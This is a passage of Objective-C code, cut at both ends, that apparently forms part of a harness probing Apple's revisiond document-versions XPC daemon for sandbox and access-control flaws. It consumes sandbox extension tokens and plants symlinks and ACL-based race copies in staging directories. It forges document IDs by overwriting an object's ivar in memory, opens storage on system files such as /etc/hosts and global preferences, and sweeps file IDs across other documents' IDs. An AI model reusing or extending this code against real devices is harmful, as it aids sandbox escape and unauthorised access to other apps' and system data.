                                            unlink(copyTarget.fileSystemRepresentation);
#if __has_include(<sys/acl.h>)
                                            if (aclSetRc == 0) {
                                                acl_t (*fnAclInitClr)(int) = (acl_t (*)(int))dlsym(RTLD_DEFAULT, "acl_init");
                                                int (*fnAclSfClr)(const char *, acl_type_t, acl_t) = (int (*)(const char *, acl_type_t, acl_t))dlsym(RTLD_DEFAULT, "acl_set_file");
                                                int (*fnAclFreeClr)(void *) = (int (*)(void *))dlsym(RTLD_DEFAULT, "acl_free");
                                                if (fnAclInitClr && fnAclSfClr && fnAclFreeClr) {
                                                    acl_t emptyAcl = fnAclInitClr(0);
                                                    if (emptyAcl) {
                                                        fnAclSfClr(liveStgPfx.fileSystemRepresentation, ACL_TYPE_EXTENDED, emptyAcl);
                                                        fnAclFreeClr(emptyAcl);
                                                    }
                                                }
                                            }
#endif
                                        [report appendFormat:@"  GS stagingAclCopy(112487): aclSet=%d(%d) aclCnt=%d tmpUid=%d wr=%d race=%d cpyMod=%d cpyUid=%d sz=%lld mode=0%o nl=%u xa=%zd err=%@ body=%@ | plainLink=(lnk=%d/%d,ok=%d,err=%@,uid=%d,sz=%lld,m=0%o,nl=%u,body=%@)\n",
                                         aclSetRc, aclSetErr, aclGotCnt, stgTmpUid, stgOpenWrOk, stgRaceWon, stgCopyMod, stgCopyUid,
                                         ctSz, ctMode, ctNlink, ctXaSz, cpyCreateErr,
                                         stgCopyBody.length ? stgCopyBody : @"empty",
                                         plLinkRc, plLinkErr, plOk, plErr, plUid, plSz, plMode, plNlink,
                                         plBody ?: @"nil"];
                                        }
                                    }
                                }

                                // List + get + setOptions + mergeInfo on the live same-nx sid=1 session
                                if (protocol_getMethodDescription(gsProto, listStSel, YES, YES).name != NULL) {
                                    __block NSString *sameListRes = @"WAIT";
                                    dispatch_semaphore_t lSem = dispatch_semaphore_create(0);
                                    id pL = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        sameListRes = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                        dispatch_semaphore_signal(lSem);
                                    }];
                                    void (^lBlk)(NSArray *, NSData *, NSData *, id, NSError *) = ^(NSArray *arr, NSData *ld1, NSData *ld2, id st, NSError *e) {
                                        sameListRes = [NSString stringWithFormat:@"cnt=%ld d1=%lu d2=%lu st=%@ err=%@",
                                                       arr ? (long)arr.count : -1L, (unsigned long)ld1.length, (unsigned long)ld2.length,
                                                       st ? @"Y" : @"N", e ? e.localizedDescription : @"none"];
                                        dispatch_semaphore_signal(lSem);
                                    };
                                    ((void (*)(id, SEL, int64_t, NSString *, uint64_t, uint64_t, NSData *, void (^)(NSArray *, NSData *, NSData *, id, NSError *)))objc_msgSend)(
                                        pL, listStSel, (int64_t)testRemoteId, @"com.apple.documentversions", 0ULL, 0ULL, nil, lBlk);
                                    dispatch_semaphore_wait(lSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    [report appendFormat:@"  NSXPC(same-nx sid=%llu) listAdditions: %@\n", testRemoteId, sameListRes];
                                }

                                struct objc_method_description setMd = protocol_getMethodDescription(gsProto, setOptSel, YES, YES);
                                struct objc_method_description mergeMd = protocol_getMethodDescription(gsProto, mergeInfoSel, YES, YES);
                                [report appendFormat:@"  NSXPC extraSigs2: getOne=%@ setOpt=(%s|%@) merge=(%s|%@)\n",
                                 repSigDesc(getOneSel),
                                 setMd.types ?: "none", repSigDesc(setOptSel),
                                 mergeMd.types ?: "none", repSigDesc(mergeInfoSel)];

                                NSString *qRegName = [NSString stringWithFormat:@"kp5_stg_reg_%d", getpid()];
                                NSString *qDirName = [NSString stringWithFormat:@"kp5_stg_dir_%d", getpid()];
                                if (protocol_getMethodDescription(gsProto, getOneSel, YES, YES).name != NULL) {
                                    for (NSString *targetName in @[qRegName, qDirName]) {
                                        __block NSString *g1Res = @"WAIT";
                                        dispatch_semaphore_t g1Sem = dispatch_semaphore_create(0);
                                        id pG1 = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                            g1Res = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                            dispatch_semaphore_signal(g1Sem);
                                        }];
                                        void (^g1Blk)(NSDictionary *, NSData *, NSData *, NSError *) = ^(NSDictionary *info, NSData *gd1, NSData *gd2, NSError *e) {
                                            id uObj = info[@"u"];
                                            NSString *uPath = [uObj isKindOfClass:NSURL.class] ? ((NSURL *)uObj).path : ([uObj isKindOfClass:NSString.class] ? (NSString *)uObj : nil);
                                            NSString *symCheck = @"n/a";
                                            if (gd2.length > 0 && ((const char *)gd2.bytes)[gd2.length - 1] == '\0' && uPath) {
                                                typedef int64_t (*KPSbC5)(const char *);
                                                typedef int (*KPSbR5)(int64_t);
                                                KPSbC5 sc5 = (KPSbC5)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
                                                KPSbR5 sr5 = (KPSbR5)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
                                                int64_t gh = sc5 ? sc5((const char *)gd2.bytes) : -1;
                                                struct stat ust = {0};
                                                int uls = lstat(uPath.fileSystemRepresentation, &ust);
                                                if ([targetName isEqualToString:qDirName]) {
                                                    NSString *symP = [uPath stringByAppendingPathComponent:@"sym_hosts"];
                                                    struct stat sst = {0};
                                                    int sls = lstat(symP.fileSystemRepresentation, &sst);
                                                    char rl[128] = {0};
                                                    ssize_t rlen = readlink(symP.fileSystemRepresentation, rl, sizeof(rl) - 1);
                                                    if (rlen >= 0) rl[rlen] = '\0';
                                                    int sfd2 = open(symP.fileSystemRepresentation, O_RDONLY);
                                                    int sopenErr = (sfd2 >= 0) ? 0 : errno;
                                                    if (sfd2 >= 0) close(sfd2);
                                                    symCheck = [NSString stringWithFormat:@"uls=%d(m=0%o),sym_ls=%d(m=0%o,rl=%s,open=%d)",
                                                                uls, (unsigned)ust.st_mode, sls, (unsigned)sst.st_mode, rlen >= 0 ? rl : "err", sopenErr];
                                                } else {
                                                    int rfd = open(uPath.fileSystemRepresentation, O_RDONLY);
                                                    int ropenErr = (rfd >= 0) ? 0 : errno;
                                                    if (rfd >= 0) close(rfd);
                                                    symCheck = [NSString stringWithFormat:@"uls=%d(m=0%o,open=%d)", uls, (unsigned)ust.st_mode, ropenErr];
                                                }
                                                if (gh >= 0 && sr5) sr5(gh);
                                            }
                                            g1Res = [NSString stringWithFormat:@"info=%lu u=%@ d1=%lu d2=%lu(%@) err=%@",
                                                     (unsigned long)info.count, uPath ?: @"nil",
                                                     (unsigned long)gd1.length, (unsigned long)gd2.length, symCheck,
                                                     e ? e.localizedDescription : @"none"];
                                            dispatch_semaphore_signal(g1Sem);
                                        };
                                        ((void (*)(id, SEL, int64_t, NSString *, NSString *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                            pG1, getOneSel, (int64_t)testRemoteId, @"com.apple.documentversions", targetName, g1Blk);
                                        dispatch_semaphore_wait(g1Sem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                        [report appendFormat:@"  NSXPC(same-nx sid=%llu) getOne('%@'): %@\n", testRemoteId, targetName, g1Res];
                                    }
                                }

                                if (setMd.name != NULL && setMd.types != NULL) {
                                    NSMethodSignature *sSig = [NSMethodSignature signatureWithObjCTypes:setMd.types];
                                    const char *valType = (sSig.numberOfArguments > 5) ? [sSig getArgumentTypeAtIndex:5] : "?";
                                    __block NSString *optRes = @"WAIT";
                                    dispatch_semaphore_t oSem3 = dispatch_semaphore_create(0);
                                    id pOpt = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        optRes = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                        dispatch_semaphore_signal(oSem3);
                                    }];
                                    void (^optBlk)(BOOL, NSError *) = ^(BOOL ok, NSError *e) {
                                        optRes = [NSString stringWithFormat:@"ok=%d err=%@", (int)ok, e ? e.localizedDescription : @"none"];
                                        dispatch_semaphore_signal(oSem3);
                                    };
                                    if (valType[0] == '@') {
                                        ((void (*)(id, SEL, int64_t, NSString *, NSString *, id, void (^)(BOOL, NSError *)))objc_msgSend)(
                                            pOpt, setOptSel, (int64_t)testRemoteId, @"com.apple.documentversions", qRegName, @1, optBlk);
                                    } else {
                                        ((void (*)(id, SEL, int64_t, NSString *, NSString *, uint64_t, void (^)(BOOL, NSError *)))objc_msgSend)(
                                            pOpt, setOptSel, (int64_t)testRemoteId, @"com.apple.documentversions", qRegName, 1ULL, optBlk);
                                    }
                                    dispatch_semaphore_wait(oSem3, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    [report appendFormat:@"  NSXPC(same-nx sid=%llu) setOptions(t=%s): %@\n", testRemoteId, valType, optRes];
                                }

                                // Test listAdditionsUnderPath on a clean isolated connection while holding openD2Ext vs PerUID paths
                                if (protocol_getMethodDescription(gsProto, listPathSel, YES, YES).name != NULL && openD2ExtData.length > 0 && openD2Path) {
                                    typedef int64_t (*KPSbC6)(const char *);
                                    typedef int (*KPSbR6)(int64_t);
                                    KPSbC6 sc6 = (KPSbC6)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
                                    KPSbR6 sr6 = (KPSbR6)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
                                    int64_t hExt = sc6 ? sc6((const char *)openD2ExtData.bytes) : -1;
                                    NSString *cleanD2Path = [openD2Path hasSuffix:@"."] ? [openD2Path substringToIndex:openD2Path.length - 1] : openD2Path;
                                    NSString *docVerSub = cleanD2Path ? [cleanD2Path stringByAppendingPathComponent:@"com.apple.documentversions"] : nil;
                                    NSString *adjPerUid = (xpcDocId > 1) ? [NSString stringWithFormat:@"/private/var/mobile/.DocumentRevisions-V100/PerUID/501/%llx", (unsigned long long)(xpcDocId - 1)] : nil;
                                    NSMutableArray<NSString *> *extCands = [NSMutableArray array];
                                    if (cleanD2Path) [extCands addObject:cleanD2Path];
                                    if (docVerSub) [extCands addObject:docVerSub];
                                    if (liveStgPfx) [extCands addObject:liveStgPfx];
                                    if (adjPerUid) [extCands addObject:adjPerUid];
                                    for (NSString *candP in extCands) {
                                        id nxLp = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                        [nxLp setRemoteObjectInterface:openIface];
                                        __block NSString *lpNxSt = @"LIVE";
                                        __block NSString *lp2Res = @"WAIT";
                                        dispatch_semaphore_t lp2Sem = dispatch_semaphore_create(0);
                                        [nxLp setInterruptionHandler:^{ lpNxSt = @"INTERRUPTED"; dispatch_semaphore_signal(lp2Sem); }];
                                        [nxLp setInvalidationHandler:^{ lpNxSt = @"INVALIDATED"; dispatch_semaphore_signal(lp2Sem); }];
                                        [nxLp resume];
                                        id pLp2 = [nxLp remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                            lp2Res = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                            dispatch_semaphore_signal(lp2Sem);
                                        }];
                                        ((void (*)(id, SEL, NSString *, NSString *, uint64_t, uint64_t, NSData *, void (^)(NSArray *, id, NSError *)))objc_msgSend)(
                                            pLp2, listPathSel, candP, @"com.apple.documentversions", 0ULL, 0ULL, nil, ^(NSArray *arr, id st, NSError *e) {
                                                lp2Res = [NSString stringWithFormat:@"cnt=%ld st=%@ err=%@",
                                                          arr ? (long)arr.count : -1L, st ? @"Y" : @"N", e ? e.localizedDescription : @"none"];
                                                dispatch_semaphore_signal(lp2Sem);
                                            });
                                        dispatch_semaphore_wait(lp2Sem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                        [nxLp invalidate];
                                        [report appendFormat:@"  NSXPC(iso extHeld) listUnderPath('%@'): %@ (nx=%@)\n", candP, lp2Res, lpNxSt];
                                    }
                                    if (hExt >= 0 && sr6) sr6(hExt);
                                }

                                // Isolated mergeAdditionInfoValueInStorage tests (binPlist / xmlPlist / dict / str)
                                if (mergeMd.name != NULL && mergeMd.types != NULL) {
                                    NSMethodSignature *mSig = [NSMethodSignature signatureWithObjCTypes:mergeMd.types];
                                    const char *mValType = (mSig.numberOfArguments > 5) ? [mSig getArgumentTypeAtIndex:5] : "?";
                                    if (mValType[0] == '@') {
                                        NSDictionary *sampleDict = @{ @"kp_meta": @"v31", @"kp_num": @1 };
                                        NSData *binPlist = [NSPropertyListSerialization dataWithPropertyList:sampleDict
                                                                                                     format:NSPropertyListBinaryFormat_v1_0
                                                                                                    options:0
                                                                                                      error:nil] ?: [NSData data];
                                        NSData *xmlPlist = [NSPropertyListSerialization dataWithPropertyList:sampleDict
                                                                                                     format:NSPropertyListXMLFormat_v1_0
                                                                                                    options:0
                                                                                                      error:nil] ?: [NSData data];
                                        NSArray<id> *mInputs = @[
                                            binPlist,
                                            xmlPlist,
                                            @{ @"kp_meta": @"v31" },
                                            @"kp_meta_str"
                                        ];
                                        NSArray<NSString *> *mLabels = @[@"binPlist", @"xmlPlist", @"dict", @"str"];
                                        for (NSUInteger mi = 0; mi < mInputs.count; mi++) {
                                            id nxMrg = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                            [nxMrg setRemoteObjectInterface:openIface];
                                            __block NSString *mNxSt = @"LIVE";
                                            __block NSString *mrgRes = @"WAIT";
                                            dispatch_semaphore_t mSem = dispatch_semaphore_create(0);
                                            [nxMrg setInterruptionHandler:^{ mNxSt = @"INTERRUPTED"; dispatch_semaphore_signal(mSem); }];
                                            [nxMrg setInvalidationHandler:^{ mNxSt = @"INVALIDATED"; dispatch_semaphore_signal(mSem); }];
                                            [nxMrg resume];
                                            __block NSNumber *mSidNum = nil;
                                            dispatch_semaphore_t mOSem = dispatch_semaphore_create(0);
                                            id pMrgO = [nxMrg remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                                mrgRes = [NSString stringWithFormat:@"OPEN_ERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                                dispatch_semaphore_signal(mOSem);
                                            }];
                                            ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                pMrgO, openStorSel, fh, 3ULL + mi, docIdObj ?: @(xpcDocId), ^(NSNumber *num, NSData *d1, NSData *d2, NSError *e) {
                                                    (void)d1; (void)d2; (void)e;
                                                    mSidNum = num;
                                                    dispatch_semaphore_signal(mOSem);
                                                });
                                            dispatch_semaphore_wait(mOSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                            if (mSidNum) {
                                                id pMrg = [nxMrg remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                                    mrgRes = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                                    dispatch_semaphore_signal(mSem);
                                                }];
                                                ((void (*)(id, SEL, int64_t, NSString *, NSString *, id, void (^)(BOOL, NSError *)))objc_msgSend)(
                                                    pMrg, mergeInfoSel, (int64_t)(3ULL + mi), @"com.apple.documentversions", qRegName, mInputs[mi], ^(BOOL ok, NSError *e) {
                                                        mrgRes = [NSString stringWithFormat:@"ok=%d err=%@", (int)ok, e ? e.localizedDescription : @"none"];
                                                        dispatch_semaphore_signal(mSem);
                                                    });
                                                dispatch_semaphore_wait(mSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                if (mi == 0 && [mNxSt isEqualToString:@"LIVE"] && protocol_getMethodDescription(gsProto, getOneSel, YES, YES).name != NULL) {
                                                    __block NSString *rbRes = @"WAIT";
                                                    dispatch_semaphore_t rbSem = dispatch_semaphore_create(0);
                                                    id pRb = [nxMrg remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                                        rbRes = [NSString stringWithFormat:@"RB_ERR(%ld)", (long)err.code];
                                                        dispatch_semaphore_signal(rbSem);
                                                    }];
                                                    ((void (*)(id, SEL, int64_t, NSString *, NSString *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                        pRb, getOneSel, (int64_t)(3ULL + mi), @"com.apple.documentversions", qRegName, ^(NSDictionary *info, NSData *gd1, NSData *gd2, NSError *ge) {
                                                            (void)gd1; (void)gd2;
                                                            NSString *desc = info ? [[[info description] stringByReplacingOccurrencesOfString:@"\n" withString:@" "] stringByReplacingOccurrencesOfString:@"    " withString:@" "] : @"nil";
                                                            if (desc.length > 180) desc = [[desc substringToIndex:180] stringByAppendingString:@"..."];
                                                            rbRes = [NSString stringWithFormat:@"info=%@ err=%@",
                                                                     desc,
                                                                     ge ? ge.localizedDescription : @"none"];
                                                            dispatch_semaphore_signal(rbSem);
                                                        });
                                                    dispatch_semaphore_wait(rbSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                                    mrgRes = [mrgRes stringByAppendingFormat:@" readback=(%@)", rbRes];
                                                }
                                            }
                                            [nxMrg invalidate];
                                            [report appendFormat:@"  NSXPC(iso mergeInfo %@): %@ (nx=%@)\n", mLabels[mi], mrgRes, mNxSt];
                                        }
                                    } else {
                                        [report appendFormat:@"  NSXPC(iso mergeInfo): SKIP_NON_OBJ(%s)\n", mValType];
                                    }
                                }

                                // Cross-docID getFileIdForDocumentId:onDevice:reply: probe
                                if (protocol_getMethodDescription(gsProto, getFidSel, YES, YES).name != NULL && fhStatRc == 0) {
                                    uint64_t probeDids[] = { 1ULL, 2ULL, 3ULL, 5ULL, 10ULL, 11ULL, (xpcDocId > 1 ? xpcDocId - 1 : 1ULL), xpcDocId };
                                    NSMutableArray<NSString *> *fidArr = [NSMutableArray array];
                                    for (size_t fi = 0; fi < sizeof(probeDids) / sizeof(probeDids[0]); fi++) {
                                        __block NSString *fOut = @"WAIT";
                                        dispatch_semaphore_t fSem = dispatch_semaphore_create(0);
                                        id pF = [nxOpen remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                            fOut = [NSString stringWithFormat:@"err%ld", (long)err.code];
                                            dispatch_semaphore_signal(fSem);
                                        }];
                                        ((void (*)(id, SEL, uint64_t, int32_t, void (^)(uint64_t, int64_t, int32_t)))objc_msgSend)(
                                            pF, getFidSel, probeDids[fi], (int32_t)fhSt.st_dev, ^(uint64_t fid, int64_t v2, int32_t v3) {
                                                fOut = [NSString stringWithFormat:@"%llu(%lld,%d)", fid, v2, v3];
                                                dispatch_semaphore_signal(fSem);
                                            });
                                        dispatch_semaphore_wait(fSem, dispatch_time(DISPATCH_TIME_NOW, 600 * NSEC_PER_MSEC));
                                        [fidArr addObject:[NSString stringWithFormat:@"%llu=%@", probeDids[fi], fOut]];
                                    }
                                    [report appendFormat:@"  NSXPC(same-nx) getFileIdSweep: [%@]\n", [fidArr componentsJoinedByString:@", "]];
                                }
                                // Keep additions until post-iso tests (replaceWithStgDirSym + cleanup runs before closing fh)
                                (void)remAddsSel;

                                if (liveStgSbH >= 0) {
                                    typedef int (*KPSbRelease4)(int64_t);
                                    KPSbRelease4 sr4 = (KPSbRelease4)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
                                    if (sr4) sr4(liveStgSbH);
                                }
                                if (protocol_getMethodDescription(gsProto, closeStSel, YES, YES).name != NULL) {
                                    ((void (*)(id, SEL, int64_t))objc_msgSend)(pOpen, closeStSel, (int64_t)testRemoteId);
                                }
                            }
                            [nxOpen invalidate];
                            [report appendFormat:@"  NSXPC(iso-opt0) permStorageOpen(rem=%llu,doc=%@): %@ (nx=%@)\n",
                             testRemoteId, docIdObj ?: @(xpcDocId), openRes, openNxSt];

                            // Isolated sessions with exact GSProtocol reply block signatures (list=5 args, get=4 args)
                            [KPLog.shared setBreadcrumb:@"xpc:rev:iso_list_get"];
                            [KPLog.shared append:@"[xpc.daemons] revisiond iso list/get start"];
                            for (NSString *subOp in @[@"list", @"get"]) {
                                id nxSub = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                [nxSub setRemoteObjectInterface:openIface];
                                __block NSString *subNxSt = @"LIVE";
                                __block NSNumber *subSid = nil;
                                dispatch_semaphore_t oSem2 = dispatch_semaphore_create(0);
                                [nxSub setInterruptionHandler:^{ subNxSt = @"INTERRUPTED"; dispatch_semaphore_signal(oSem2); }];
                                [nxSub setInvalidationHandler:^{ subNxSt = @"INVALIDATED"; dispatch_semaphore_signal(oSem2); }];
                                [nxSub resume];
                                id pSubOpen = [nxSub remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                    (void)err;
                                    dispatch_semaphore_signal(oSem2);
                                }];
                                uint64_t subRemoteId = 2ULL;
                                ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                    pSubOpen, openStorSel, fh, subRemoteId, docIdObj ?: @(xpcDocId), ^(NSNumber *num, NSData *d1, NSData *d2, NSError *e) {
                                        (void)d1; (void)d2; (void)e;
                                        subSid = num;
                                        dispatch_semaphore_signal(oSem2);
                                    });
                                dispatch_semaphore_wait(oSem2, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                __block NSString *subRes = @"SKIP_NO_SID";
                                int64_t callSid = (int64_t)subRemoteId;
                                if (subSid) {
                                    dispatch_semaphore_t opSem = dispatch_semaphore_create(0);
                                    id pOp = [nxSub remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        subRes = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                        dispatch_semaphore_signal(opSem);
                                    }];
                                    if ([subOp isEqualToString:@"list"] && protocol_getMethodDescription(gsProto, listStSel, YES, YES).name != NULL) {
                                        void (^listBlk)(NSArray *, NSData *, NSData *, id, NSError *) = ^(NSArray *arr, NSData *ld1, NSData *ld2, id st, NSError *e) {
                                            subRes = [NSString stringWithFormat:@"cnt=%ld d1=%lu d2=%lu st=%@ err=%@",
                                                      arr ? (long)arr.count : -1L, (unsigned long)ld1.length, (unsigned long)ld2.length,
                                                      st ? @"Y" : @"N", e ? e.localizedDescription : @"none"];
                                            dispatch_semaphore_signal(opSem);
                                        };
                                        ((void (*)(id, SEL, int64_t, NSString *, uint64_t, uint64_t, NSData *, void (^)(NSArray *, NSData *, NSData *, id, NSError *)))objc_msgSend)(
                                            pOp, listStSel, callSid, @"com.apple.documentversions", 0ULL, 0ULL, nil, listBlk);
                                        dispatch_semaphore_wait(opSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    } else if ([subOp isEqualToString:@"get"] && protocol_getMethodDescription(gsProto, getAddsSel, YES, YES).name != NULL) {
                                        void (^getBlk)(NSArray *, NSData *, NSData *, NSError *) = ^(NSArray *arr, NSData *gd1, NSData *gd2, NSError *e) {
                                            NSString *elemCls = (arr.count > 0 && arr.firstObject) ? NSStringFromClass([arr.firstObject class]) : @"none";
                                            subRes = [NSString stringWithFormat:@"cnt=%ld(%@) d1=%lu d2=%lu err=%@",
                                                      arr ? (long)arr.count : -1L, elemCls, (unsigned long)gd1.length, (unsigned long)gd2.length,
                                                      e ? e.localizedDescription : @"none"];
                                            dispatch_semaphore_signal(opSem);
                                        };
                                        NSString *targetRegName = [NSString stringWithFormat:@"kp5_stg_reg_%d", getpid()];
                                        ((void (*)(id, SEL, int64_t, NSString *, NSArray *, void (^)(NSArray *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                            pOp, getAddsSel, callSid, @"com.apple.documentversions", @[targetRegName], getBlk);
                                        dispatch_semaphore_wait(opSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    }
                                }
                                [nxSub invalidate];
                                [report appendFormat:@"  NSXPC(iso-%@) rem=%lld num=%@: %@ (nx=%@)\n", subOp, callSid, subSid ?: @"nil", subRes, subNxSt];
                            }
                            (void)hintSel;

                            // Boundary probes for permStorageOpen: mismatched docID with own fh + baseline readable handle
                            [KPLog.shared setBreadcrumb:@"xpc:rev:openCases"];
                            [KPLog.shared append:@"[xpc.daemons] revisiond openCases start"];
                            if (docIdClsDbg && docIdObj) {
                                struct { const char *label; uint64_t altDoc; const char *path; } openCases[] = {
                                    { "fh+docid_minus1", (xpcDocId > 1 ? xpcDocId - 1 : 1), NULL },
                                    { "fh+docid_1", 1ULL, NULL },
                                    { "fh+docid_2", 2ULL, NULL },
                                    { "fh+docid_3", 3ULL, NULL },
                                    { "fh+docid_4", 4ULL, NULL },
                                    { "fh+docid_5", 5ULL, NULL },
                                    { "fh+docid_10", 10ULL, NULL },
                                    { "etc_hosts+ownDoc", xpcDocId, "/etc/hosts" },
                                    { "pref+ownDoc", xpcDocId, "/private/var/mobile/Library/Preferences/.GlobalPreferences.plist" },
                                    { "pref+docid_5", 5ULL, "/private/var/mobile/Library/Preferences/.GlobalPreferences.plist" },
                                    { "pref+docid_10", 10ULL, "/private/var/mobile/Library/Preferences/.GlobalPreferences.plist" },
                                    { "tz+ownDoc", xpcDocId, "/private/var/db/timezone/zoneinfo/UTC" },
                                    { "tz+docid_5", 5ULL, "/private/var/db/timezone/zoneinfo/UTC" },
                                    { "sc+ownDoc", xpcDocId, "/private/var/preferences/SystemConfiguration/preferences.plist" }
                                };
                                for (size_t ci = 0; ci < sizeof(openCases) / sizeof(openCases[0]); ci++) {
                                    NSFileHandle *cFh = openCases[ci].path ? [NSFileHandle fileHandleForReadingAtPath:[NSString stringWithUTF8String:openCases[ci].path]] : fh;
                                    if (!cFh) continue;
                                    id cDocArg = [docIdObj copy];
                                    if (openCases[ci].altDoc != xpcDocId && cDocArg) {
                                        unsigned int ivCnt = 0;
                                        Ivar *ivs = class_copyIvarList(docIdClsDbg, &ivCnt);
                                        if (ivs) {
                                            for (unsigned int ii = 0; ii < ivCnt; ii++) {
                                                const char *iname = ivar_getName(ivs[ii]);
                                                const char *itype = ivar_getTypeEncoding(ivs[ii]);
                                                if (iname && itype && (strcmp(itype, "Q") == 0 || strcmp(itype, "q") == 0) && strstr(iname, "documentID")) {
                                                    ptrdiff_t off = ivar_getOffset(ivs[ii]);
                                                    *(uint64_t *)((uint8_t *)(__bridge void *)cDocArg + off) = openCases[ci].altDoc;
                                                }
                                            }
                                            free(ivs);
                                        }
                                    }
                                    id nxC = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                    [nxC setRemoteObjectInterface:openIface];
                                    __block NSString *cNxSt = @"LIVE";
                                    __block NSString *cRes = @"WAIT";
                                    dispatch_semaphore_t cSem3 = dispatch_semaphore_create(0);
                                    [nxC setInterruptionHandler:^{ cNxSt = @"INTERRUPTED"; dispatch_semaphore_signal(cSem3); }];
                                    [nxC setInvalidationHandler:^{ cNxSt = @"INVALIDATED"; dispatch_semaphore_signal(cSem3); }];
                                    [nxC resume];
                                    id pC = [nxC remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        cRes = [NSString stringWithFormat:@"XPCERR(%ld:%@)", (long)err.code, err.localizedDescription];
                                        dispatch_semaphore_signal(cSem3);
                                    }];
                                    void (^cBlk)(NSNumber *, NSData *, NSData *, NSError *) = ^(NSNumber *num, NSData *d1, NSData *d2, NSError *e) {
                                        cRes = [NSString stringWithFormat:@"num=%@ d1=%lu d2=%lu err=%@",
                                                num ?: @"nil", (unsigned long)d1.length, (unsigned long)d2.length, e ? e.localizedDescription : @"none"];
                                        dispatch_semaphore_signal(cSem3);
                                    };
                                    ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                        pC, openStorSel, cFh, 0ULL, cDocArg ?: docIdObj, cBlk);
                                    dispatch_semaphore_wait(cSem3, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    [nxC invalidate];
                                    if (openCases[ci].path) [cFh closeFile];
                                    [report appendFormat:@"  NSXPC(iso-opt0) permOpen(%s): %@ (nx=%@)\n", openCases[ci].label, cRes, cNxSt];
                                }
                                // Probe follow-up listAdditionsOfStorage(rem=0/1) on etc_hosts+ownDoc and tz+ownDoc where permOpen returned err=none with num=nil
                                for (NSString *nilPath in @[@"/etc/hosts", @"/private/var/db/timezone/zoneinfo/UTC"]) {
                                    NSFileHandle *nFh = [NSFileHandle fileHandleForReadingAtPath:nilPath];
                                    if (!nFh) continue;
                                    id nxNil = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                    [nxNil setRemoteObjectInterface:openIface];
                                    __block NSString *nSt = @"LIVE", *nList0 = @"WAIT", *nList1 = @"WAIT";
                                    dispatch_semaphore_t nSem = dispatch_semaphore_create(0);
                                    [nxNil setInterruptionHandler:^{ nSt = @"INTERRUPTED"; dispatch_semaphore_signal(nSem); }];
                                    [nxNil setInvalidationHandler:^{ nSt = @"INVALIDATED"; dispatch_semaphore_signal(nSem); }];
                                    [nxNil resume];
                                    id pNil = [nxNil remoteObjectProxyWithErrorHandler:^(NSError *err) {
                                        nList0 = [NSString stringWithFormat:@"XPCERR(%ld)", (long)err.code];
                                        dispatch_semaphore_signal(nSem);
                                    }];
                                    ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                        pNil, openStorSel, nFh, 1ULL, docIdObj ?: @(xpcDocId), ^(NSNumber *num, NSData *d1, NSData *d2, NSError *e) {
                                            (void)num; (void)d1; (void)d2; (void)e;
                                            dispatch_semaphore_signal(nSem);
                                        });
                                    dispatch_semaphore_wait(nSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    if (protocol_getMethodDescription(gsProto, listStSel, YES, YES).name != NULL) {
                                        dispatch_semaphore_t l0Sem = dispatch_semaphore_create(0);
